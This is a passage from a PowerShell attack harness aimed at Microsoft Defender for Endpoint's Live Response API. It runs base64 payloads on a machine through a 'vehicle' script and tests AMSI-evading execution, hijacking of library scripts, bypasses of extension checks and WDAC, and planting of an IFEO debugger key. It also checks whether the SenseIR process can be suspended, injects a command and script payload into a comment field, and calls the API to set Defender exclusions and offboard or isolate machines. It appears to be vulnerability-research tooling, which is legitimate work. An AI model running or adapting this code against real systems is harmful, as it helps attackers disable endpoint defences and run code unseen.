    Run-B64Test -Id '11.18_engine_event' -Mid $MidPrimary -ValidatePattern 'METHOD=M18_ENGINE|ENGINE_OUT=' -Code @'
Write-Output "METHOD=M18_ENGINE"
$global:engineResult = $null
Register-EngineEvent -SourceIdentifier "ProbeEvent" -Action { $global:engineResult = "ENGINE_OUT=TRUE PID=$PID" } | Out-Null
$null = New-Event -SourceIdentifier "ProbeEvent"
Start-Sleep 1
Write-Output $global:engineResult
Unregister-Event -SourceIdentifier "ProbeEvent" -EA SilentlyContinue
Write-Output "USER=$(whoami)"
'@

    # 11.19 -- RunspacePool (separate AMSI context per pool)
    Run-B64Test -Id '11.19_runspace_pool' -Mid $MidPrimary -ValidatePattern 'METHOD=M19_RSPOOL|POOL_OUT=' -Code @'
Write-Output "METHOD=M19_RSPOOL"
$pool = [System.Management.Automation.Runspaces.RunspaceFactory]::CreateRunspacePool(1,1)
$pool.Open()
$ps = [PowerShell]::Create()
$ps.RunspacePool = $pool
$ps.AddScript('Write-Output "POOL_OUT=TRUE PID=$PID USER=$(whoami)"')
$result = $ps.Invoke()
$result | ForEach-Object { Write-Output $_ }
$ps.Dispose()
$pool.Close()
'@

    # 11.20 -- Format string expression evaluation
    Run-B64Test -Id '11.20_format_expr' -Mid $MidPrimary -ValidatePattern 'METHOD=M20_FORMAT|FORMAT_OUT=' -Code @'
Write-Output "METHOD=M20_FORMAT"
$result = "$([ScriptBlock]::Create('whoami').Invoke())"
Write-Output "FORMAT_OUT=$result"
'@

} else {
    for ($i = 1; $i -le 20; $i++) { $Script:Results["11.$('{0:D2}' -f $i)_method"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
}

# ============================================================
# SECTION 12 — REMOVED (indirect methods out of scope)
# 11 indirect methods (cmd.exe, WMI, CIM, mshta, etc.) spawn child
# processes outside SenseIR tree, losing forensic context.
# Documented as separate finding: forensic chain escape.
# ============================================================

# ============================================================
# SECTION 13 â€" MULTI-COMMAND & CHAIN TESTS
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 13 â€" Multi-Command & Chain Tests'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 13.01 â€" Dual RunScript in one API call
    Write-Host '[TEST] 13.01_dual_runscript ...'
    Start-Sleep $Script:ExecDelay
    $b64_1 = B64 'Write-Output "CMD1_OK=TRUE"'
    $b64_2 = B64 'Write-Output "CMD2_OK=TRUE"'
    $cmds13_01 = @(
        @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$b64_1})},
        @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$b64_2})}
    )
    $sub13_01 = Submit-LR -Mid $MidPrimary -Commands $cmds13_01 -Comment '13.01_dual'
    if ($sub13_01.Success) {
        $res13_01 = Get-Output -ActionId $sub13_01.Response.id
        $Script:Results['13.01_dual_runscript'] = @{ Status = if ($res13_01.Output -match 'CMD1_OK|CMD2_OK') {'PASS'} else {'FAIL_NO_MATCH'}; Output = $res13_01.Output.Substring(0,[Math]::Min(500,$res13_01.Output.Length)); Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.01_dual_runscript'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_01.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.01_dual_runscript'].Status)"

    # 13.02 â€" 5x RunScript in one API call
    Write-Host '[TEST] 13.02_5x_runscript ...'
    Start-Sleep $Script:ExecDelay
    $cmds13_02 = @()
    for ($n = 1; $n -le 5; $n++) {
        $b = B64 "Write-Output `"BATCH_$n=OK`""
        $cmds13_02 += @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$b})}
    }
    $sub13_02 = Submit-LR -Mid $MidPrimary -Commands $cmds13_02 -Comment '13.02_5x'
    if ($sub13_02.Success) {
        $res13_02 = Get-Output -ActionId $sub13_02.Response.id
        $Script:Results['13.02_5x_runscript'] = @{ Status = if ($res13_02.Output -match 'BATCH_1=OK') {'PASS'} else {'FAIL_NO_MATCH'}; Output = $res13_02.Output.Substring(0,[Math]::Min(500,$res13_02.Output.Length)); Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.02_5x_runscript'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_02.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.02_5x_runscript'].Status)"

    # 13.03 â€" PutFile + RunScript chain
    Write-Host '[TEST] 13.03_putfile_chain ...'
    Start-Sleep $Script:ExecDelay
    $cmds13_03 = @(
        @{type='PutFile'; params=@(@{key='FileName';value='probe_context.ps1'})},
        @{type='RunScript'; params=@(@{key='ScriptName';value='probe_context.ps1'})}
    )
    $sub13_03 = Submit-LR -Mid $MidPrimary -Commands $cmds13_03 -Comment '13.03_chain'
    if ($sub13_03.Success) {
        $Script:Results['13.03_putfile_chain'] = @{ Status = 'PASS'; Output = "HTTP=201 CHAIN=PutFile+RunScript"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.03_putfile_chain'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_03.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.03_putfile_chain'].Status)"

    # 13.04 â€" Triple chain: PutFile + RunScript + GetFile
    Write-Host '[TEST] 13.04_triple_chain ...'
    Start-Sleep $Script:ExecDelay
    $tripleB64 = B64 "'TRIPLE_CHAIN_OK' | Out-File C:\Windows\Temp\triple_proof.txt -Force; Write-Output 'TRIPLE_WRITE_DONE'"
    $cmds13_04 = @(
        @{type='PutFile'; params=@(@{key='FileName';value='probe_context.ps1'})},
        @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$tripleB64})},
        @{type='GetFile'; params=@(@{key='Path';value='C:\Windows\Temp\triple_proof.txt'})}
    )
    $sub13_04 = Submit-LR -Mid $MidPrimary -Commands $cmds13_04 -Comment '13.04_triple'
    if ($sub13_04.Success) {
        $Script:Results['13.04_triple_chain'] = @{ Status = 'PASS'; Output = "HTTP=201 CHAIN=PutFile+RunScript+GetFile"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.04_triple_chain'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_04.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.04_triple_chain'].Status)"

    # 13.05 â€" Library hijack: use random tenant .ps1 with B64 payload
    Write-Host '[TEST] 13.05_library_hijack ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $allLib = Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers $Script:Headers
        $randomScript = ($allLib.value | Where-Object { $_.fileName -match '\.ps1$' -and $_.fileName -ne $Script:VehicleScript } | Get-Random).fileName
        if ($randomScript) {
            $hijackB64 = B64 'Write-Output "HIJACK_OK=TRUE USER=$(whoami)"'
            Run-RunScript -Id '13.05_library_hijack' -Mid $MidPrimary -ScriptName $randomScript `
                -ScriptArgs $hijackB64 `
                -ValidatePattern 'HIJACK_OK=TRUE|system'
        } else {
            $Script:Results['13.05_library_hijack'] = @{ Status = 'SKIP'; Output = 'No alternative .ps1 in Library'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        }
    } catch { $Script:Results['13.05_library_hijack'] = @{ Status = 'FAIL'; Output = $_.Exception.Message; Timestamp = (Get-Date -Format 'HH:mm:ss') } }

    # 13.06 â€" Extension bypass: upload .py, execute as PS
    Write-Host '[TEST] 13.06_ext_py ...'
    Start-Sleep $Script:ExecDelay
    $r1306 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='executor_b64.py'} -Comment '13.06_ext_py'
    $Script:Results['13.06_ext_py'] = @{ Status = if ($r1306.HttpStatus -eq 201) {'EXTENSION_ACCEPTED'} else {"REJECTED_$($r1306.HttpStatus)"}; HttpStatus = $r1306.HttpStatus; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  HTTP=$($r1306.HttpStatus)"

    # 13.07 â€" Extension bypass: upload .txt, execute as PS
    Write-Host '[TEST] 13.07_ext_txt ...'
    Start-Sleep $Script:ExecDelay
    $r1307 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='probe_context.txt'} -Comment '13.07_ext_txt'
    $Script:Results['13.07_ext_txt'] = @{ Status = if ($r1307.HttpStatus -eq 201) {'EXTENSION_ACCEPTED'} else {"REJECTED_$($r1307.HttpStatus)"}; HttpStatus = $r1307.HttpStatus; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  HTTP=$($r1307.HttpStatus)"

    # 13.08 â€" Library overwrite anti-forensics
    Run-B64Test -Id '13.08_lib_overwrite' -Mid $MidPrimary -ValidatePattern 'OVERWRITE_TEST=' -Code @'
Write-Output "OVERWRITE_TEST=CHECK"
# Library overwrite leaves zero AH trace â€" documented in TECHNIQUES.md
# This test confirms executor still works after potential overwrite
Write-Output "USER=$(whoami)"
Write-Output "VEHICLE_INTACT=TRUE"
'@

} else {
    for ($i = 1; $i -le 8; $i++) { $Script:Results["13.$('{0:D2}' -f $i)_chain"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
}

# ============================================================
# SECTION 14 â€" EXPANSION TARGETS F61-F68
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 14 â€" Expansion Targets F61-F68'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 14.01 â€" Full wrapper template extraction (F61)
    Run-B64Test -Id '14.01_wrapper_extract' -Mid $MidPrimary -ValidatePattern 'WRAPPER_TEMPLATE=|Command' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $utf16 = [Text.Encoding]::Unicode.GetString($bytes)
    # Search for the wrapper template pattern
    $patterns = @('Command "& {', '-ExecutionPolicy', 'FullLanguage', 'NonInteractive', 'WindowStyle Hidden')
    foreach ($p in $patterns) {
        $idx = $utf16.IndexOf($p)
        if ($idx -ge 0) {
            $ctx = $utf16.Substring([Math]::Max(0,$idx-30), [Math]::Min(200, $utf16.Length - [Math]::Max(0,$idx-30)))
            $ctx = $ctx -replace '[^\x20-\x7e]', '.'
            Write-Output "WRAPPER_TEMPLATE=$p AT=$idx CTX=$($ctx.Substring(0,[Math]::Min(100,$ctx.Length)))"
        }
    }
} else { Write-Output "DLL_NOT_FOUND" }
'@

    # 14.02 â€" Delay-load DLL plant in writable CWD (F62)
    Run-B64Test -Id '14.02_dll_plant' -Mid $MidPrimary -ValidatePattern 'DLL_PLANT=|CWD_WRITABLE=' -Code @'
$cwd = (Get-Location).Path
$downloads = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads"
$writable = try { $t = Join-Path $downloads "test_$([Guid]::NewGuid().ToString().Substring(0,4)).tmp"; [IO.File]::WriteAllText($t,"t"); Remove-Item $t; "TRUE" } catch { "FALSE" }
Write-Output "CWD=$cwd"
Write-Output "CWD_WRITABLE=$writable"
Write-Output "DLL_PLANT=CHECK_ONLY"
# Note: actual DLL planting is a separate finding validation, not automated to avoid side effects
$delayLoads = @("version.dll","dbghelp.dll","winhttp.dll","wldap32.dll","userenv.dll","profapi.dll","cryptsp.dll")
foreach ($d in $delayLoads) {
    $exists = Test-Path (Join-Path $downloads $d)
    Write-Output "DELAY_LOAD=$d EXISTS=$exists"
}
'@

    # 14.03 â€" WDAC bypass: policies active but FullLanguage forced (F63)
    Run-B64Test -Id '14.03_wdac_bypass' -Mid $MidPrimary -ValidatePattern 'WDAC_POLICIES=|LANGMODE=' -Code @'
$wdacPolicies = Get-ChildItem "C:\Windows\System32\CodeIntegrity\CiPolicies\Active" -EA SilentlyContinue
Write-Output "WDAC_POLICIES=$($wdacPolicies.Count)"
Write-Output "LANGMODE=$($ExecutionContext.SessionState.LanguageMode)"
Write-Output "EXECPOL=$(Get-ExecutionPolicy)"
if ($wdacPolicies.Count -gt 0 -and $ExecutionContext.SessionState.LanguageMode -eq 'FullLanguage') {
    Write-Output "WDAC_BYPASS=CONFIRMED_FULLLANGUAGE_DESPITE_WDAC"
} else { Write-Output "WDAC_BYPASS=NO_WDAC_OR_CLM" }
Write-Output "USER=$(whoami)"
'@

    # 14.04 â€" SenseIR ETW provider status (F64)
    Run-B64Test -Id '14.04_etw_status' -Mid $MidPrimary -ValidatePattern 'ETW_PROVIDERS=|SENSE_ETW=' -Code @'
$providers = Get-EtwTraceProvider -EA SilentlyContinue | Where-Object { $_.DisplayName -match 'Sense|Defender|ATP' -or $_.Guid -match 'fae96d09|b6d775ef' }
Write-Output "ETW_PROVIDERS=$($providers.Count)"
$providers | Select-Object -First 5 | ForEach-Object { Write-Output "SENSE_ETW=$($_.Guid) NAME=$($_.DisplayName) LEVEL=$($_.Level)" }
# Check if we can query trace sessions
$sessions = Get-EtwTraceSession -EA SilentlyContinue
Write-Output "ETW_SESSIONS=$($sessions.Count)"
Write-Output "USER=$(whoami)"
'@

    # 14.05 â€" AuthenticodeHashCalcEnabled registry key (F65)
    Run-B64Test -Id '14.05_hash_calc' -Mid $MidPrimary -ValidatePattern 'HASH_CALC_ENABLED=|HASH_CALC=' -Code @'
$paths = @(
    "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection",
    "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SenseIR",
    "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SenseIR\Capabilities"
)
foreach ($p in $paths) {
    try {
        $props = Get-ItemProperty $p -EA Stop
        $props.PSObject.Properties | Where-Object { $_.Name -match 'Hash|Authenticode|Verify|Sign' } | ForEach-Object {
            Write-Output "HASH_CALC=$($_.Name)=$($_.Value) PATH=$p"
        }
    } catch {}
}
Write-Output "HASH_CALC_ENABLED=CHECK_COMPLETE"
Write-Output "USER=$(whoami)"
'@

    # 14.06 â€" IFEO abuse: Image File Execution Options (F66)
    Run-B64Test -Id '14.06_ifeo' -Mid $MidPrimary -ValidatePattern 'IFEO_|IMAGE_FILE' -Code @'
# Check if IFEO strings exist in DLL
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $asc = [Text.Encoding]::ASCII.GetString($bytes)
    $ifeo = if ($asc -match 'Image File Execution') { "FOUND" } else { "NOT_FOUND" }
    Write-Output "IFEO_IN_DLL=$ifeo"
}
# Check IFEO registry for any MDE-related entries
$ifeoPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
$mdeProcs = @("SenseIR.exe","MsSense.exe","MpCmdRun.exe")
foreach ($proc in $mdeProcs) {
    $key = Join-Path $ifeoPath $proc
    $exists = Test-Path $key
    Write-Output "IFEO_KEY=$proc EXISTS=$exists"
    if ($exists) { $debugger = (Get-ItemProperty $key -EA SilentlyContinue).Debugger; Write-Output "IFEO_DEBUGGER=$debugger" }
}
# Check if we can write IFEO keys (writable = abusable)
$testKey = Join-Path $ifeoPath "notepad.exe"
$writable = try { New-Item $testKey -Force | Out-Null; Set-ItemProperty $testKey -Name "Debugger" -Value "cmd.exe /c echo IFEO_WRITE=TRUE &"; $v = (Get-ItemProperty $testKey).Debugger; Remove-Item $testKey -Force; "TRUE" } catch { "FALSE" }
Write-Output "IFEO_WRITABLE=$writable"
Write-Output "USER=$(whoami)"
'@

    # 14.07 â€" GetFile path traversal from CWD (F67)
    Write-Host '[TEST] 14.07_getfile_traversal ...'
    Start-Sleep $Script:ExecDelay
    $cmds14_07 = @(@{type='GetFile'; params=@(@{key='Path';value='C:\Windows\System32\drivers\etc\hosts'})})
    $sub14_07 = Submit-LR -Mid $MidPrimary -Commands $cmds14_07 -Comment '14.07_getfile_traversal'
    if ($sub14_07.Success) {
        $res14_07 = Get-Output -ActionId $sub14_07.Response.id
        $Script:Results['14.07_getfile_traversal'] = @{ Status = if ($res14_07.Status -eq 'Succeeded') {'PASS_TRAVERSAL'} else {'BLOCKED'}; Output = "ACTION=$($res14_07.Status)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['14.07_getfile_traversal'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub14_07.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['14.07_getfile_traversal'].Status)"

    # 14.08 â€" API Comment field injection (F68)
    Write-Host '[TEST] 14.08_comment_inject ...'
    Start-Sleep $Script:ExecDelay
    $maliciousComment = '$(whoami); <script>alert(1)</script>; SELECT * FROM --'
    $r14_08 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName=$Script:VehicleScript} -Comment $maliciousComment
    $Script:Results['14.08_comment_inject'] = @{ Status = if ($r14_08.HttpStatus -eq 201) {'COMMENT_ACCEPTED'} else {"REJECTED_$($r14_08.HttpStatus)"}; HttpStatus = $r14_08.HttpStatus; Note = '201=comment not sanitized, injection possible'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  HTTP=$($r14_08.HttpStatus) (201=not sanitized)"

    # 14.09 — OData injection depth ($select, $expand)
    Write-Host '[TEST] 14.09_odata_depth ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        # Test $select to extract specific fields
        $odataUrl = "$Script:BaseUrl/machineactions?`$filter=status eq 'Succeeded'&`$top=5&`$select=id,machineId,type,requestor"
        $r1409 = Invoke-RestMethod -Uri $odataUrl -Headers $Script:Headers -EA Stop
        $Script:Results['14.09_odata_depth'] = @{ Status = 'ODATA_SELECT_ACCEPTED'; Output = "RESULTS=$($r1409.value.Count) FIELDS=$($r1409.value[0].PSObject.Properties.Name -join ',')"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $Script:Results['14.09_odata_depth'] = @{ Status = "HTTP_$code"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.09_odata_depth'].Status)"

    # 14.10 — SenseIR suspend test (freeze the watchdog)
    Run-B64Test -Id '14.10_senseir_suspend' -Mid $MidPrimary -ValidatePattern 'SUSPEND_TEST=|SENSEIR_STATUS=' -Code @'
Write-Output "SUSPEND_TEST=START"
$sir = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($sir) {
    Write-Output "SENSEIR_PID=$($sir.Id) STATUS=Running"
    # Check if we CAN suspend (don't actually do it to avoid breaking the session)
    $sig = @"
[DllImport("ntdll.dll")]
public static extern int NtSuspendProcess(IntPtr processHandle);
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
[DllImport("kernel32.dll")]
public static extern bool CloseHandle(IntPtr hObject);
"@
    $nt = Add-Type -MemberDefinition $sig -Name "SuspendProbe" -Namespace "LaraC2" -PassThru
    $h = [LaraC2.SuspendProbe]::OpenProcess(0x0800, $false, $sir.Id)
    $canSuspend = $h -ne [IntPtr]::Zero
    if ($canSuspend) { [LaraC2.SuspendProbe]::CloseHandle($h) | Out-Null }
    Write-Output "SENSEIR_STATUS=CAN_SUSPEND=$canSuspend"
    Write-Output "NOTE=Not actually suspending to preserve session"
} else { Write-Output "SENSEIR_NOT_FOUND" }
Write-Output "USER=$(whoami)"
'@

    # 14.11 — API $metadata discovery
    Write-Host '[TEST] 14.11_api_metadata ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $metadataEndpoints = @(
        "$Script:BaseUrl/`$metadata",
        "$Script:BaseUrl/../`$metadata",
        "https://api.securitycenter.microsoft.com/`$metadata"
    )
    $metaResults = @()
    foreach ($ep in $metadataEndpoints) {
        try {
            $r = Invoke-WebRequest -Uri $ep -Headers $Script:Headers -UseBasicParsing -EA Stop
            $metaResults += "ENDPOINT=$ep STATUS=$([int]$r.StatusCode) SIZE=$($r.Content.Length)"
        } catch {
            $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
            $metaResults += "ENDPOINT=$ep STATUS=$code"
        }
    }
    $Script:Results['14.11_api_metadata'] = @{ Status = 'METADATA_CHECKED'; Output = ($metaResults -join "`n"); Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $($metaResults -join ' | ')"

    # 14.12 — IFEO debugger chain test
    Run-B64Test -Id '14.12_ifeo_chain' -Mid $MidPrimary -ValidatePattern 'IFEO_CHAIN=|DEBUGGER_SET=' -Code @'
Write-Output "IFEO_CHAIN=START"
$ifeoPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
# Test on a safe target (notepad.exe) - NOT on MDE binaries
$testTarget = "notepad.exe"
$testKey = Join-Path $ifeoPath $testTarget
try {
    New-Item $testKey -Force -EA Stop | Out-Null
    Set-ItemProperty $testKey -Name "Debugger" -Value "cmd.exe /c echo IFEO_TRIGGERED & " -EA Stop
    $val = (Get-ItemProperty $testKey -EA Stop).Debugger
    Write-Output "DEBUGGER_SET=$val"
    Write-Output "IFEO_CHAIN=PLANTED_ON=$testTarget"
    # Clean up
    Remove-Item $testKey -Force -EA SilentlyContinue
    Write-Output "IFEO_CHAIN=CLEANED"
} catch { Write-Output "IFEO_CHAIN=FAIL $_" }
Write-Output "USER=$(whoami)"
'@

    # 14.13 — RunCustomPlaybook (undocumented action)
    Write-Host '[TEST] 14.13_custom_playbook ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $body = @{Comment='probe';PlaybookId='00000000-0000-0000-0000-000000000000'} | ConvertTo-Json
        $r = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runCustomPlaybook" -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing -EA Stop
        $Script:Results['14.13_custom_playbook'] = @{ Status = "HTTP_$([int]$r.StatusCode)"; Output = "PLAYBOOK_ACCEPTED SIZE=$($r.Content.Length)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['14.13_custom_playbook'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(200,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.13_custom_playbook'].Status)"

    # 14.14 — SetExclusion (set Defender exclusion via API)
    Write-Host '[TEST] 14.14_set_exclusion ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $body = @{Comment='probe';ExclusionType='Path';Value='C:\Windows\Temp\probe_exclusion_test'} | ConvertTo-Json
        $r = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/setExclusion" -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing -EA Stop
        $Script:Results['14.14_set_exclusion'] = @{ Status = "EXCLUSION_ACCEPTED_$([int]$r.StatusCode)"; Output = "SIZE=$($r.Content.Length)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['14.14_set_exclusion'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(200,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.14_set_exclusion'].Status)"

    # 14.15 — OffBoard probe (can we offboard a machine?)
    Write-Host '[TEST] 14.15_offboard_probe ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $body = @{Comment='probe_only_do_not_offboard'} | ConvertTo-Json
        $r = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/offboard" -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing -EA Stop
        $Script:Results['14.15_offboard_probe'] = @{ Status = "OFFBOARD_ACCEPTED_$([int]$r.StatusCode)"; Output = "CRITICAL_OFFBOARD_WORKS"; Note = 'Machine offboarding via API - CRITICAL finding'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['14.15_offboard_probe'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(200,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.15_offboard_probe'].Status)"

    # 14.16 — RestrictCodeExecution probe
    Write-Host '[TEST] 14.16_restrict_code ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $body = @{Comment='probe_only'} | ConvertTo-Json
        $r = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/restrictCodeExecution" -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing -EA Stop
        $Script:Results['14.16_restrict_code'] = @{ Status = "RESTRICT_ACCEPTED_$([int]$r.StatusCode)"; Output = "RESTRICT_CODE_WORKS"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['14.16_restrict_code'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(200,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.16_restrict_code'].Status)"

    # 14.17 — Isolate probe (can we isolate a machine?)
    Write-Host '[TEST] 14.17_isolate_probe ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    try {
        $body = @{Comment='probe_only_do_not_isolate';IsolationType='Selective'} | ConvertTo-Json
        $r = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/isolate" -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing -EA Stop
        $Script:Results['14.17_isolate_probe'] = @{ Status = "ISOLATE_ACCEPTED_$([int]$r.StatusCode)"; Output = "CRITICAL_ISOLATE_WORKS"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        # IMMEDIATELY cancel if accepted
        try {
            $actionId = (ConvertFrom-Json $r.Content).id
            Invoke-RestMethod -Uri "$Script:BaseUrl/machineActions/$actionId/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"cancel_probe"}' -ContentType 'application/json' | Out-Null
        } catch {}
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $eb = ''; try { $s = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($s); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results['14.17_isolate_probe'] = @{ Status = "HTTP_$code"; Output = "ERR=$($eb.Substring(0,[Math]::Min(200,$eb.Length)))"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['14.17_isolate_probe'].Status)"

} else {
    for ($i = 1; $i -le 17; $i++) { $Script:Results["14.$('{0:D2}' -f $i)_expansion"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
}

# ============================================================
# FINAL SUMMARY
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'FINAL SUMMARY'
Write-Host '============================================================'

$pass   = ($Script:Results.Values | Where-Object { $_.Status -match '^PASS|ACCEPTED_201|ZERO_EVENTS|EXTENSION_ACCEPTED|DETECTION_GAPS|COMMENT_ACCEPTED|PASS_TRAVERSAL' }).Count
$fail   = ($Script:Results.Values | Where-Object { $_.Status -match '^FAIL|SUBMIT_FAIL|UNEXPECTED' }).Count
$skip   = ($Script:Results.Values | Where-Object { $_.Status -match '^SKIP|SKIPPED' }).Count
$total  = $Script:Results.Count

# Per-section summary
$sections = @{}
foreach ($key in $Script:Results.Keys) {
    $sec = if ($key -match '^(\d+)\.') { $Matches[1] } else { '?' }
    if (-not $sections[$sec]) { $sections[$sec] = @{pass=0;fail=0;skip=0;total=0} }
    $sections[$sec].total++
    if ($Script:Results[$key].Status -match '^PASS|ACCEPTED|ZERO_EVENTS|EXTENSION_ACCEPTED|DETECTION_GAPS|COMMENT_ACCEPTED|PASS_TRAVERSAL') { $sections[$sec].pass++ }
    elseif ($Script:Results[$key].Status -match '^SKIP') { $sections[$sec].skip++ }
    else { $sections[$sec].fail++ }
}
Write-Host "TOTAL: $total  |  PASS: $pass  |  FAIL: $fail  |  SKIP: $skip"
Write-Host ''
Write-Host 'PER-SECTION:'
foreach ($s in ($sections.Keys | Sort-Object { [int]$_ })) {
    $d = $sections[$s]
